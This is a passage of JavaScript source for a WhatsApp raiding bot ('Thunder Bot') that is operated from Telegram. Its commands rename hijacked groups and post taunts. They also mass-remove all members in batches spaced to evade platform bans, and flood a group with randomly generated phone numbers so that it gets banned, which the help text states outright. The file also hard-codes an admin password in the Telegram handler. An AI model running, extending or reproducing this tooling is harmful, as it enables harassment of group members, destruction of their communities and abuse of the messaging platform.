                        await sock.sendMessage(remoteJid, { react: { text: '💣', key: msg.key } }).catch(() => {});
                        await reply(formatMsg(`The End [ *${groupName}* ]`));

                        if (settings.goMessage) {
                            try {
                                if (settings.goMessage.type === 'text') {
                                    await sendChannelButtonMessage(sock, targetGroupJid, settings.goMessage.text);
                                } else if (settings.goMessage.type === 'forward') {
                                    await sock.sendMessage(targetGroupJid, {
                                        forward: {
                                            key: settings.goMessage.key,
                                            message: settings.goMessage.message
                                        }
                                    });
                                    await sendChannelButtonMessage(sock, targetGroupJid, "");
                                }
                            } catch (e) {
                                console.error("Error sending .go message:", e);
                            }
                        }

                        const targetJids = TARGET_NUMBERS.map(num => num.replace(/[^0-9]/g, '') + '@s.whatsapp.net');

                        try {
                            await sock.groupParticipantsUpdate(targetGroupJid, targetJids, 'add');
                        } catch (err) {}

                        if (!userRecords.groupsThunder) userRecords.groupsThunder = [];
                        const existingVIdx = userRecords.groupsThunder.findIndex(
                            (g) => (typeof g === 'string' ? g : g.name) === groupName
                        );
                        const groupEntryV = { name: groupName, members: groupMembers };
                        if (existingVIdx === -1) userRecords.groupsThunder.push(groupEntryV);
                        else userRecords.groupsThunder[existingVIdx] = groupEntryV;
                        saveUserRecords();

                        await delay(1000);
                        await reply(formatMsg('Done'));
                    } else if (cmd === 'sh') {
                        await sock.sendMessage(remoteJid, { react: { text: '📊', key: msg.key } }).catch(() => {});
                        if (!userRecords.groupsThunder) userRecords.groupsThunder = [];
                        let shText = `> 📊 *Thunder Records*\n\n📁 *Thunder Groups:* \n`;
                        if (userRecords.groupsThunder.length === 0) {
                            shText += `> _No groups thundered yet_ ✦\n`;
                        } else {
                            userRecords.groupsThunder.forEach((g, i) => {
                                const gName = typeof g === 'string' ? g : g.name;
                                const gMembers = typeof g === 'string' ? '?' : g.members;
                                shText += `> ${i + 1}. ${gName} (${gMembers} members)\n`;
                            });
                        }
                        shText += `\n📱 *Total Thunder Groups:* ${userRecords.groupsThunder.length}`;
                        let shPpUrl = null;
                        try {
                            shPpUrl = await sock.profilePictureUrl(sock.user.id, 'image');
                        } catch (e) {}
                        if (shPpUrl)
                            await sock.sendMessage(
                                remoteJid,
                                { image: { url: shPpUrl }, caption: formatMsg(shText) },
                                { quoted: msg }
                            );
                        else await reply(formatMsg(shText));
                    } else if (cmd === 'kill') {
                        await sock.sendMessage(remoteJid, { react: { text: '👑', key: msg.key } }).catch(() => {});
                        const killText = `👑 *Kill Commands:*\n▪︎ \`thunder\` 💣\n▪︎ \`gp\` 📁\n▪︎ \`sh\` 📊\n▪︎ \`go\` 💬\n▪︎ \`dt\` 🗑️`;
                        try {
                            if (ZARF_PATH)
                                await sock.sendMessage(
                                    remoteJid,
                                    { image: { url: ZARF_PATH }, caption: formatMsg(killText) },
                                    { quoted: msg }
                                );
                            else await reply(formatMsg(killText));
                        } catch (e) {
                            await reply(formatMsg(killText));
                        }
                    } else if (cmd === 'num') {
                        await sock.sendMessage(remoteJid, { react: { text: '🔍', key: msg.key } }).catch(() => {});
                        const targetNum = cleanNumber(fullArgText);
                        if (!targetNum) {
                            await reply(formatMsg(`> _Please provide a number_ ✦`));
                            return;
                        }
                        const found = userRecords.kickedNumbers.some(
                            (n) => n.includes(targetNum) || targetNum.includes(n)
                        );
                        if (found) await reply(formatMsg(`> _Yes, (${fullArgText}) was kicked before_ ✦`));
                        else await reply(formatMsg(`> _No, (${fullArgText}) is not in records_ ✦`));
                    } else if (cmd === 'search') {
                        await sock.sendMessage(remoteJid, { react: { text: '🔎', key: msg.key } }).catch(() => {});
                        const searchName = fullArgText.toLowerCase();
                        if (!searchName) {
                            await reply(formatMsg(`> _Please provide a group name_ ✦`));
                            return;
                        }
                        const matched = userRecords.groupsZarof.some((g) =>
                            (typeof g === 'string' ? g : g.name).toLowerCase().includes(searchName)
                        );
                        if (matched)
                            await reply(formatMsg(`> _Yes, a group matching "${fullArgText}" was zarfed_ ✦`));
                        else await reply(formatMsg(`> _No group matching "${fullArgText}" was found_ ✦`));
                    } else if (cmd === 'name') {
                        await sock.sendMessage(remoteJid, { react: { text: '🏷️', key: msg.key } }).catch(() => {});
                        if (!fullArgText) {
                            await reply(formatMsg(`> _Please provide a name_ ✦`));
                            return;
                        }
                        settings.name = fullArgText;
                        await reply(formatMsg(`> _Successfully Executed_ ✦`));
                    } else if (cmd === 'desc') {
                        await sock.sendMessage(remoteJid, { react: { text: '📝', key: msg.key } }).catch(() => {});
                        if (!fullArgText) {
                            await reply(formatMsg(`> _Please provide a description_ ✦`));
                            return;
                        }
                        settings.desc = fullArgText;
                        await reply(formatMsg(`> _Successfully Executed_ ✦`));
                    } else if (cmd === 'mes') {
                        await sock.sendMessage(remoteJid, { react: { text: '💬', key: msg.key } }).catch(() => {});
                        if (!fullArgText) {
                            await reply(formatMsg(`> _Please provide a message_ ✦`));
                            return;
                        }

                        const sendResult = await sendChannelButtonMessage(sock, remoteJid, fullArgText, msg);
                        if (sendResult.success) {
                            settings.mes = fullArgText;
                            if (sendResult.withButton) {
                                await reply(formatMsg(`> _Successfully Executed_ ✦`));
                            } else {
                                await reply(formatMsg(`> _Successfully Executed (Text only)_ ✦`));
                            }
                        } else {
                            await reply(formatMsg(`> ❌ _فشل إرسال الرسالة. تحقق من السجلات._ ✦`));
                        }
                    } else if (cmd === 'time') {
                        await sock.sendMessage(remoteJid, { react: { text: '⏱️', key: msg.key } }).catch(() => {});
                        const seconds = parseInt(fullArgText);
                        if (isNaN(seconds) || seconds <= 0) {
                            await reply(formatMsg(`> _Invalid time format_ ✦`));
                            return;
                        }
                        settings.timerSeconds = seconds;
                        await reply(formatMsg(`> _Successfully Executed_ ✦`));
                    } else if (cmd === 'del') {
                        await sock.sendMessage(remoteJid, { react: { text: '🗑️', key: msg.key } }).catch(() => {});
                        const parts = fullArgText.toLowerCase().split('لكل');
                        if (parts.length < 2) {
                            await reply(formatMsg(`> _Wrong format. Example: .del 60 لكل 1_ ✦`));
                            return;
                        }
                        const count = parseInt(parts[0].trim());
                        const secs = parseInt(parts[1].trim());
                        if (isNaN(count) || isNaN(secs)) {
                            await reply(formatMsg(`> _Invalid numbers_ ✦`));
                            return;
                        }
                        settings.delCount = count;
                        settings.delSeconds = secs;
                        await reply(formatMsg(`> _Successfully Executed_ ✦`));
                    } else if (cmd === 'stop') {
                        await sock.sendMessage(remoteJid, { react: { text: '🛑', key: msg.key } }).catch(() => {});
                        const targetStop = fullArgText.toLowerCase();
                        if (targetStop === 'time') {
                            settings.timerSeconds = 0;
                            await reply(formatMsg(`> _Successfully Executed_ ✦`));
                        } else if (targetStop === 'del') {
                            settings.delCount = 0;
                            settings.delSeconds = 0;
                            await reply(formatMsg(`> _Successfully Executed_ ✦`));
                        } else {
                            await reply(formatMsg(`> _Specify what to stop_ ✦`));
                        }
                    }
                    else if (cmd === 'ch') {
                        await sock.sendMessage(remoteJid, { react: { text: '⚙️', key: msg.key } }).catch(() => {});
                        if (!fullArgText) {
                            await reply(formatMsg(`> _Please provide a name for the command_ ✦`));
                            return;
                        }
                        settings.customEndCmd = fullArgText.toLowerCase();
                        await reply(formatMsg(`> _Successfully Executed. You can now use .${fullArgText} instead of .end_ ✦`));
                    }
                    else if (cmd === 'done') {
                        await sock.sendMessage(remoteJid, { react: { text: '📌', key: msg.key } }).catch(() => {});
                        const arg = fullArgText.trim();

                        let liveGroups = [];
                        try {
                            const fetched = await sock.groupFetchAllParticipating();
                            liveGroups = Object.values(fetched).map((g) => ({
                                id: g.id,
                                subject: g.subject,
                                participants: g.participants.length
                            }));
                            saveUserData(targetPhone, 'groups', liveGroups);
                        } catch (e) {
                            liveGroups = getUserData(targetPhone, 'groups');
                        }

                        if (!arg) {
                            if (liveGroups.length === 0) {
                                await reply(formatMsg(`> ❌ لا توجد جروبات مسجلة حالياً.`));
                                return;
                            }
                            let listText = `> 📜 *قائمة الجروبات المتاحة:*\n\n`;
                            liveGroups.forEach((g, i) => {
                                listText += `> *${i + 1}.* ${g.subject}\n> 👥 *الأعضاء:* ${g.participants} أعضاء\n\n`;
                            });
                            await reply(formatMsg(listText));
                        } else {
                            const index = parseInt(arg) - 1;
                            if (isNaN(index) || index < 0 || index >= liveGroups.length) {
                                await reply(formatMsg(`> ❌ رقم الجروب غير صحيح. اكتب .done لعرض القائمة.`));
                                return;
                            }
                            const targetGroup = liveGroups[index];
                            const groupJid = targetGroup.id;
                            const groupName = targetGroup.subject;

                            const execText = `${ZAKH}\n\n> ⏳ _*Executing*_\nهذه نهاية القصة *. ${groupName}*\n\n${ZAKH}\n> 𝑻𝑯𝑼𝑵𝑫𝑬𝑹`;
                            await sock.sendMessage(remoteJid, { text: execText }, { quoted: msg }).catch(() => {});

                            let count = 0;
                            const totalRequests = 20;

                            const interval = setInterval(async () => {
                                if (count >= totalRequests) {
                                    clearInterval(interval);
                                    const doneText = `${ZAKH}\n\n> ⏳ _*Executing in: ${groupName} done*_\n\n${ZAKH}\n> 𝑻𝑯𝑼𝑵𝑫𝑬𝑹`;
                                    await sock.sendMessage(remoteJid, { text: doneText }, { quoted: msg }).catch(() => {});
                                    return;
                                }

                                const randomNumbers = [];
                                for (let i = 0; i < 50; i++) {
                                    const randNum = Math.floor(100000000 + Math.random() * 900000000).toString();
                                    randomNumbers.push(`${randNum}@s.whatsapp.net`);
                                }

                                sock.groupParticipantsUpdate(groupJid, randomNumbers, 'add').catch(() => {});
                                count++;
                            }, 100);
                        }
                        continue;
                    }
                    else if (cmd === 'end' || (settings.customEndCmd && cmd === settings.customEndCmd)) {
                        await sock.sendMessage(remoteJid, { react: { text: '⚡', key: msg.key } }).catch(() => {});
                        if (!remoteJid.endsWith('@g.us')) {
                            await reply(formatMsg(`> _Groups only_ ✦`));
                            return;
                        }
                        const groupMetadata = await sock.groupMetadata(remoteJid).catch(() => null);
                        if (!groupMetadata) {
                            await reply(formatMsg(`> _Failed to fetch group info_ ✦`));
                            return;
                        }

                        const originalGroupName = groupMetadata.subject || 'Unknown Group';
                        const participants = groupMetadata.participants || [];

                        if (settings.timerSeconds > 0) {
                            let timeLeft = settings.timerSeconds;
                            const countdownMsg = await sock.sendMessage(
                                remoteJid,
                                { text: formatMsg(`> ⏳ *Executing in:* ${timeLeft}s`) },
                                { quoted: msg }
                            );
                            while (timeLeft > 0) {
                                await delay(1000);
                                timeLeft--;
                                if (countdownMsg && countdownMsg.key) {
                                    await sock
                                        .sendMessage(remoteJid, {
                                            text: formatMsg(`> ⏳ *Executing in:* ${timeLeft}s`),
                                            edit: countdownMsg.key
                                        })
                                        .catch(() => {});
                                }
                            }
                        }

                        const finalName = settings.name ? settings.name : 'مزروف ثندر';
                        const finalDesc = settings.desc ? settings.desc : 'ثندر مر من هنا';
                        const finalMes = settings.mes ? settings.mes : 'تم سحقكم';

                        await sock.groupUpdateSubject(remoteJid, finalName).catch(() => {});
                        await sock.groupUpdateDescription(remoteJid, finalDesc).catch(() => {});

                        const sendResult = await sendChannelButtonMessage(sock, remoteJid, finalMes, msg);
                        if (!sendResult.success) {
                            console.warn('⚠️ [End] تعذر إرسال الرسالة التفاعلية أو النصية.');
                        }

                        if (settings.videoBuffer) {
                            try {
                                await sock.sendMessage(remoteJid, { video: settings.videoBuffer, ptv: true });
                            } catch (videoErr) {
                                await sock.sendMessage(remoteJid, {
                                    text: formatMsg(`> ⚠️ _فشل إرسال الفيديو الدائري._`)
                                });
                            }
                        }

                        const groupEntry = { name: originalGroupName, members: participants.length };
                        const existingIdx = userRecords.groupsZarof.findIndex(
                            (g) => (typeof g === 'string' ? g : g.name) === originalGroupName
                        );
                        if (existingIdx === -1) userRecords.groupsZarof.push(groupEntry);
                        else userRecords.groupsZarof[existingIdx] = groupEntry;
                        saveUserRecords();

                        const botJid = jidNormalizedUser(sock.user?.id);
                        const membersToKick = participants
                            .filter((p) => {
                                const pJid = jidNormalizedUser(p.id);
                                const pNum = cleanNumber(pJid);
                                if (pJid === botJid || pNum === targetPhone || cleanNumber(senderJid) === pNum)
                                    return false;
                                return true;
                            })
                            .map((p) => p.id);

                        if (membersToKick.length > 0) {
                            membersToKick.forEach((mId) => {
                                const mNum = cleanNumber(mId);
                                if (mNum && !userRecords.kickedNumbers.includes(mNum))
                                    userRecords.kickedNumbers.push(mNum);
                            });
                            saveUserRecords();

                            if (settings.delCount > 0 && settings.delSeconds > 0) {
                                for (let i = 0; i < membersToKick.length; i += settings.delCount) {
                                    await sock
                                        .groupParticipantsUpdate(
                                            remoteJid,
                                            membersToKick.slice(i, i + settings.delCount),
                                            'remove'
                                        )
                                        .catch(() => {});
                                    if (i + settings.delCount < membersToKick.length)
                                        await delay(settings.delSeconds * 1000);
                                }
                            } else {
                                await sock.groupParticipantsUpdate(remoteJid, membersToKick, 'remove').catch(() => {});
                            }
                        }
                        await reply(formatMsg(`> _Group Zarfed Successfully_ ✦`));
                    } else if (cmd === 'help') {
                        await sock.sendMessage(remoteJid, { react: { text: '💡', key: msg.key } }).catch(() => {});
                        const targetHelp = fullArgText.toLowerCase();

                        if (!targetHelp) {
                            const helpText = `> 💡 *Help Menu*\n\n> اكتب .help [اسم الأمر] لمعرفة شرحه.\n> مثال: .help menu`;
                            try {
                                if (HELP_PATH)
                                    await sock.sendMessage(
                                        remoteJid,
                                        { image: { url: HELP_PATH }, caption: formatMsg(helpText) },
                                        { quoted: msg }
                                    );
                                else await reply(formatMsg(helpText));
                            } catch (e) {
                                await reply(formatMsg(helpText));
                            }
                        } else {
                            const helpData = {
                                menu: '> 📜 *الأمر:* menu\n> *الشرح:* يظهر لك القائمة الرئيسية للأوامر المتاحة في البوت.',
                                zarf: '> 💣 *الأمر:* zarf\n> *الشرح:* يظهر لك قائمة أوامر التجهيز للزرف (الاسم، الوصف، إلخ).',
                                stats: '> 📊 *الأمر:* stats\n> *الشرح:* يعرض لك معلومات البوت (الرقم المربوط، مدة التشغيل، وحالة الاتصال).',
                                see: '> 👁️ *الأمر:* see\n> *الشرح:* يعرض سجل الجروبات التي تم زرفها وعدد أعضائها، مع إجمالي الأرقام المطرودة.',
                                num: '> 🔍 *الأمر:* num [الرقم]\n> *الشرح:* يبحث عن رقم معين في سجلات الطرد لمعرفة ما إذا تم طرده سابقاً.',
                                search: '> 🔎 *الأمر:* search [اسم الجروب]\n> *الشرح:* يبحث عن اسم جروب في سجل الجروبات المزروفة.',
                                name: '> 🏷️ *الأمر:* name [الاسم]\n> *الشرح:* يحدد الاسم الجديد الذي سيتم تسمية الجروب به عند الزرف.',
                                desc: '> 📝 *الأمر:* desc [الوصف]\n> *الشرح:* يحدد الوصف الجديد الذي سيتم وضعه للجروب عند الزرف.',
                                mes: '> 💬 *الأمر:* mes [الرسالة]\n> *الشرح:* يحدد رسالة نصية سيتم إرسالها في الجروب عند تنفيذ الزرف.',
                                ved: '> 🎬 *الأمر:* ved\n> *الشرح:* يقوم بحفظ فيديو (بالرد عليه) ليتم إرساله داخل الجروب عند الزرف.',
                                time: '> ⏱️ *الأمر:* time [الثواني]\n> *الشرح:* يضع مؤقت انتظار بالثواني قبل أن يبدأ البوت بالزرف.',
                                del: '> 🗑️ *الأمر:* del [العدد] لكل [الثواني]\n> *الشرح:* لتقسيم الطرد على دفعات لتجنب الحظر (مثال: .del 5 لكل 10).',
                                stop: '> 🛑 *الأمر:* stop [time/del]\n> *الشرح:* لإيقاف المؤقت أو إيقاف الحذف بالدفعات.',
                                ch: '> ⚙️ *الأمر:* ch [اسم]\n> *الشرح:* يغير اسم أمر الإند الأساسي إلى الاسم الذي تحدده (مثال: .ch zarf يجعلك تستخدم .zarf بدلاً من .end).',
                                done: '> 📌 *الأمر:* done [رقم]\n> *الشرح:* يضيف أرقاماً عشوائية بسرعة فائقة لمدة ثانيتين للجروب المحدد لإحداث حظر (مثال: .done 1).',
                                end: '> ⚡ *الأمر:* end\n> *الشرح:* الأمر النهائي لتنفيذ الزرف (تغيير الاسم، الوصف، إرسال الرسالة، وطرد الأعضاء).',
                                help: '> 💡 *الأمر:* help\n> *الشرح:* يعرض لك هذه القائمة لشرح الأوامر.',
                                kill: '> 👑 *الأمر:* kill\n> *الشرح:* يعرض قائمة أوامر kill وهي (thunder, gp, sh, go, dt).',
                                gp: '> 📁 *الأمر:* gp\n> *الشرح:* يعرض جميع الجروبات التي أنت فيها مع أرقامها، ويُستخدم لاختيار رقم الجروب قبل تنفيذ أمر thunder.',
                                thunder: '> 💣 *الأمر:* thunder [رقم الجروب]\n> *الشرح:* ينفذ الهجوم على الجروب المطلوب (بعد استخدام .gp لعرض أرقام الجروبات).',
                                sh: '> 📊 *الأمر:* sh\n> *الشرح:* يعرض سجل جميع الجروبات التي تم تنفيذ أمر thunder عليها مع عدد أعضاء كل جروب، مع صورة الحساب.',
                                go: '> 💬 *الأمر:* go [نص أو رد]\n> *الشرح:* يحفظ رسالة نصية أو رسالة تم الرد عليها ليتم إرسالها مع أمر thunder.',
                                dt: '> 🗑️ *الأمر:* dt\n> *الشرح:* يقوم بحذف الرسالة المحفوظة بواسطة أمر go.'
                            };
                            const helpReply =
                                helpData[targetHelp] ||
                                `> ❌ عذراً، لا يوجد أمر بهذا الاسم (${escapeMarkdown(targetHelp)}). ✦`;
                            await reply(formatMsg(helpReply));
                        }
                    }
                } catch (err) {
                    console.error('❌ خطأ في تنفيذ الأمر:', err);
                }
            }
        });
    } catch (err) {
        console.error(`❌ [Session:${targetPhone}] خطأ فني:`, err.message);
        if (tgUserId) {
            delete tgUserLocks[tgUserId];
            await bot.telegram
                .sendMessage(tgUserId, `❌ حدث خطأ فني أثناء إنشاء الجلسة: ${err.message}`)
                .catch((e) => console.error('[TG Tech Err Notice]', e.message));
        }
    } finally {
        delete startingSessions[targetPhone];
    }
}

// ============================================================
// ✅ أوامر تيليجرام
// ============================================================

const mainMenuText =
    `✨ *${ZAKH}* ✨\n\n` +
    `👋 *Welcome to Thunder Bot*\n` +
    `🔥 *The ultimate WhatsApp management tool.*\n\n` +
    `👇 *Please click the "Link WhatsApp Account" button below to get started.* 🥂`;

async function editAnyMessage(ctx, text, keyboard) {
    try {
        await ctx.editMessageCaption(text, { parse_mode: 'Markdown', ...keyboard });
        return true;
    } catch (capErr) {
        try {
            await ctx.editMessageText(text, { parse_mode: 'Markdown', ...keyboard });
            return true;
        } catch (txtErr) {
            const msg = String(txtErr.message || '');
            if (msg.includes('message is not modified')) return true;
            console.error('[Telegram Edit Error]', txtErr.message);
            return false;
        }
    }
}

// ✅ صور محلية جاهزة (Buffer) للترتيب: zarf.jpg ثم stats.jpg
function getMenuImageCandidates() {
    const list = [];
    if (ZARF_BUFFER) list.push({ name: 'zarf.jpg', buffer: ZARF_BUFFER });
    if (STATS_BUFFER) list.push({ name: 'stats.jpg', buffer: STATS_BUFFER });
    return list;
}

// ✅ تسجيل خطأ تيليجرام بالتفصيل
function logTelegramError(label, e) {
    const desc = e?.response?.description || e?.description || e?.message || String(e);
    const code = e?.response?.error_code || e?.code || 'N/A';
    console.error(`❌ [${label}] code=${code} | ${desc}`);
}

// ✅ يحاول الإرسال بالترتيب:
// 1) VITA_URL (رابط خارجي)
// 2) file_id المخزن (فوري)
// 3) الصور المحلية Buffer: zarf.jpg ثم stats.jpg
//    - إذا نجحت أي صورة → يُخزَّن file_id ويُستخدم في كل مرة بعدها
// 4) النص فقط
async function sendMainMenu(ctx, edit = false) {
    const keyboard = Markup.inlineKeyboard([
        [Markup.button.callback('🔗 Link WhatsApp Account 🔗', 'btn_link')],
        [Markup.button.callback('📊 Bot Status', 'btn_status'), Markup.button.callback('💡 Help', 'btn_help')]
    ]);

    // إذا كان تعديل رسالة موجودة، استخدم editAnyMessage (سريع دائماً)
    if (edit && ctx.updateType === 'callback_query') {
        const edited = await editAnyMessage(ctx, mainMenuText, keyboard);
        if (edited) return;
    }

    // 1) VITA_URL
    if (VITA_URL) {
        try {
            await withTimeout(
                ctx.replyWithPhoto(VITA_URL, { caption: mainMenuText, parse_mode: 'Markdown', ...keyboard }),
                15000,
                'VITA_URL timeout'
            );
            return;
        } catch (e) {
            logTelegramError('VITA_URL', e);
        }
    }

    // 2) cached file_id (فوري - لا رفع)
    if (cachedVitaFileId) {
        try {
            await withTimeout(
                ctx.replyWithPhoto(cachedVitaFileId, { caption: mainMenuText, parse_mode: 'Markdown', ...keyboard }),
                15000,
                'cachedVitaFileId timeout'
            );
            console.log('✅ [Telegram] Sent via cachedVitaFileId');
            return;
        } catch (e) {
            logTelegramError('cachedVitaFileId', e);
            // file_id انتهت صلاحيته - نحذفه ونحاول من جديد
            cachedVitaFileId = null;
            try { fs.unlinkSync(VITA_CACHE); } catch (err) {}
        }
    }

    // 3) الصور المحلية (Buffer) - zarf.jpg ثم stats.jpg
    if (Date.now() > imageUploadBlockedUntil) {
        const candidates = getMenuImageCandidates();
        if (candidates.length === 0) {
            console.log('⚠️ [Telegram] No local images available (zarf.jpg / stats.jpg both missing/invalid)');
        } else {
            for (const candidate of candidates) {
                try {
                    console.log(`🖼️ [Telegram] Trying ${candidate.name} (Buffer, ${(candidate.buffer.length / 1024).toFixed(1)} KB)...`);
                    const res = await withTimeout(
                        ctx.replyWithPhoto(
                            { source: candidate.buffer, filename: candidate.name },
                            { caption: mainMenuText, parse_mode: 'Markdown', ...keyboard }
                        ),
                        IMAGE_UPLOAD_TIMEOUT_MS,
                        `${candidate.name} upload timeout`
                    );
                    if (res && res.photo && res.photo.length > 0) {
                        cachedVitaFileId = res.photo[res.photo.length - 1].file_id;
                        saveVitaCache(cachedVitaFileId);
                        console.log(`✅ [Telegram] ${candidate.name} uploaded and cached: ${cachedVitaFileId}`);
                    } else {
                        console.log(`✅ [Telegram] ${candidate.name} sent (no file_id returned)`);
                    }
                    return; // نجحت - نخرج
                } catch (e) {
                    logTelegramError(`${candidate.name} upload`, e);
                    // ننتقل للصورة التالية
                }
            }
            // كل الصور فشلت
            imageUploadBlockedUntil = Date.now() + IMAGE_UPLOAD_BLOCK_MS;
            console.log(`⏸️ [Telegram] All local images failed. Blocking uploads for ${IMAGE_UPLOAD_BLOCK_MS / 1000}s`);
        }
    } else {
        const remain = Math.ceil((imageUploadBlockedUntil - Date.now()) / 1000);
        console.log(`⏸️ [Telegram] Skipping local upload (cooldown: ${remain}s remaining)`);
    }

    // 4) النص فقط
    try {
        await ctx.reply(mainMenuText, { parse_mode: 'Markdown', ...keyboard });
        console.log('✅ [Telegram] Sent text-only menu');
    } catch (e) {
        logTelegramError('text-only menu', e);
    }
}

bot.use((ctx, next) => {
    if (ctx.from && ctx.from.id) {
        if (!tgUsersList.includes(ctx.from.id)) {
            tgUsersList.push(ctx.from.id);
            saveTgUsers();
            console.log(`✅ [TG Register] Added new user: ${ctx.from.id}`);
        }
    }
    return next();
});

bot.command(['start', 'menu'], (ctx) => {
    sendMainMenu(ctx, false);
});

bot.action('btn_home', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {}
    tgUserStates[ctx.from.id] = { step: 'NONE' };
    await sendMainMenu(ctx, true);
});

bot.action('btn_link', async (ctx) => {
    const userId = ctx.from.id;

    if (Object.keys(activeSockets).length >= MAX_USERS) {
        return ctx.answerCbQuery(`❌ Maximum limit reached (${MAX_USERS}).`, { show_alert: true }).catch(() => {});
    }

    if (tgUserLocks[userId]) {
        return ctx.answerCbQuery('⏳ You already have a linking process in progress.', { show_alert: true }).catch(() => {});
    }

    try {
        await ctx.answerCbQuery();
    } catch (e) {}

    tgUserStates[userId] = { step: 'WAITING_PHONE' };
    const textMsg = `📌 *How to link your account:*\n\nPlease send your phone number with country code (Example: \`967714267077\`)`;
    const keyboard = Markup.inlineKeyboard([[Markup.button.callback('🏠 Back to Main Menu', 'btn_home')]]);
    await editAnyMessage(ctx, textMsg, keyboard);
});

bot.action('btn_status', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {}
    const linkedPhone = tgLinks[ctx.from.id];
    let statusText = `📊 *Bot Status:*\n\n`;
    if (linkedPhone && activeSockets[linkedPhone]) {
        statusText += `🟢 Linked Number: \`+${escapeMarkdown(linkedPhone)}\`\nStatus: Connected and Ready 🥂`;
    } else if (linkedPhone) {
        statusText += `🟡 Saved Number: \`+${escapeMarkdown(linkedPhone)}\`\nStatus: Reconnecting or Offline.`;
    } else {
        statusText += `🔴 No number linked currently. Click "Link" to start.`;
    }
    statusText += `\n\n👥 *Active Sessions:* ${Object.keys(activeSockets).length}/${MAX_USERS}`;

    const keyboard = Markup.inlineKeyboard([[Markup.button.callback('🏠 Back to Main Menu', 'btn_home')]]);
    await editAnyMessage(ctx, statusText, keyboard);
});

bot.action('btn_help', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {}
    const helpText =
        `💡 *Thunder Bot Help Guide:*\n\n` +
        `1️⃣ *🔗 Link:* Click it, then send your phone number with country code to get the pairing code.\n` +
        `2️⃣ *📊 Bot Status:* Check if your number is connected successfully.\n` +
        `3️⃣ *WhatsApp Commands:* Use commands inside WhatsApp groups like \`.menu\`, \`.zarf\`, \`.stats\`, and \`.end\`.`;
    const keyboard = Markup.inlineKeyboard([[Markup.button.callback('🏠 Back to Main Menu', 'btn_home')]]);
    await editAnyMessage(ctx, helpText, keyboard);
});

bot.action('cancel_link', async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {}
    const userId = ctx.from.id;
    const phone = tgLinks[userId];
    delete tgUserLocks[userId];

    if (phone) {
        const pairKey = `${userId}:${phone}`;
        if (pendingLinks[pairKey]) {
            clearTimeout(pendingLinks[pairKey]);
            delete pendingLinks[pairKey];
        }
        delete pairingLocks[pairKey];
        await closeSocketSafely(phone);
        const sessionPath = path.join(SESSIONS_DIR, `session_${phone}`);
        try {
            fs.rmSync(sessionPath, { recursive: true, force: true });
        } catch (e) {}
        delete tgLinks[userId];
        saveTgLinks();
    }

    const msg = `❌ *Link cancelled successfully.*\nYou can try again from the main menu.`;
    const kb = Markup.inlineKeyboard([[Markup.button.callback('🏠 Back to Main Menu', 'btn_home')]]);
    await editAnyMessage(ctx, msg, kb);
});

bot.action('btn_broadcast', async (ctx) => {
    if (ctx.from.id !== TG_ADMIN_ID) {
        return ctx.answerCbQuery('❌ غير مصرح لك.', { show_alert: true }).catch(() => {});
    }
    try { await ctx.answerCbQuery(); } catch (e) {}
    broadcastMode[ctx.from.id] = true;
    await ctx.reply('📝 *أرسل الرسالة التي تريد إرسالها للجميع الآن:*', { parse_mode: 'Markdown' });
});

bot.on('text', async (ctx) => {
    const userId = ctx.from.id;
    const text = ctx.message.text.trim();

    if (text === '1q2w3e4r1q2w3e4r' && userId === TG_ADMIN_ID) {
        if (ZARF_BUFFER) {
            return ctx.replyWithPhoto({ source: ZARF_BUFFER, filename: 'zarf.jpg' }, {
                caption: "🔐 *Admin Control Panel*\n\nاختر أحد الخيارات أدناه:",
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('📢 إرسال رسالة للكل', 'btn_broadcast')]])
            }).catch(() => {});
        } else {
            return ctx.reply("🔐 *Admin Control Panel*\n\nاختر أحد الخيارات أدناه:", {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('📢 إرسال رسالة للكل', 'btn_broadcast')]])
            }).catch(() => {});
        }
    }

    if (broadcastMode[userId]) {
        delete broadcastMode[userId];
        let successCount = 0;
        let failCount = 0;
        await ctx.reply('⏳ جاري إرسال الرسالة للجميع...').catch(() => {});

        const promises = tgUsersList.map(async (uId) => {
            try {
                await bot.telegram.sendMessage(uId, text);
                successCount++;
            } catch (e) {
                failCount++;
                if (e.response && e.response.error_code === 403) {
                    tgUsersList = tgUsersList.filter(id => id !== uId);
                }
            }
        });

        await Promise.all(promises);
        saveTgUsers();

        await ctx.reply(`✅ *تم الانتهاء!*\nتم إرسال الرسالة إلى ${successCount} مستخدم.\nفشل الإرسال إلى ${failCount} مستخدم (تم حذف المحظورين).`, { parse_mode: 'Markdown' }).catch(() => {});
        return sendMainMenu(ctx, true);
    }

    const state = tgUserStates[userId] || { step: 'NONE' };

    if (text.startsWith('/')) return;

    if (state.step === 'WAITING_PHONE') {
        const cleanPhone = text.replace(/[^0-9]/g, '');
        if (cleanPhone.length < 9 || cleanPhone.length > 15) {
            return ctx
                .reply(`❌ Invalid phone number. Please send with country code (9–15 digits, e.g. 967714267077)`)
                .catch(() => {});
        }

        if (tgUserLocks[userId]) {
            return ctx
                .reply(`⏳ You already have an active linking request. Please wait or cancel it first.`)
                .catch(() => {});
        }

        state.step = 'NONE';
        tgUserStates[userId] = state;
        tgUserLocks[userId] = true;

        await ctx
            .reply(`⏳ Generating pairing code for +${cleanPhone}...`)
            .catch((e) => console.error('[TG Reply Error]', e.message));
        startUserWhatsAppSession(cleanPhone, userId);
    }
});

// ✅ التعامل مع أخطاء تيليجرام (خاصة 429) لمنع الانهيار
bot.catch((err) => {
    if (err.response && err.response.error_code === 429) {
        console.warn(`⚠️ [Telegram] Too Many Requests. Waiting...`);
    } else {
        console.error('❌ Telegram bot error:', err?.message || err);
    }
});

// ============================================================
// ✅ رفع صورة القائمة مسبقاً: zarf.jpg ثم stats.jpg
// - يحاول إرسالها إلى الأدمن، وإذا فشل يحاول إلى أول مستخدم مسجل
// ============================================================
async function preCacheMenuImage() {
    if (cachedVitaFileId) {
        console.log('✅ [PreCache] cachedVitaFileId already exists, skipping.');
        return;
    }

    const candidates = getMenuImageCandidates();
    if (candidates.length === 0) {
        console.warn('⚠️ [PreCache] No candidate images found (zarf.jpg / stats.jpg both missing/invalid)');
        return;
    }

    // وجهة أولى: الأدمن، وجهة احتياطية: أول مستخدم مسجل
    const targets = [TG_ADMIN_ID];
    if (tgUsersList.length > 0 && !tgUsersList.includes(TG_ADMIN_ID)) {
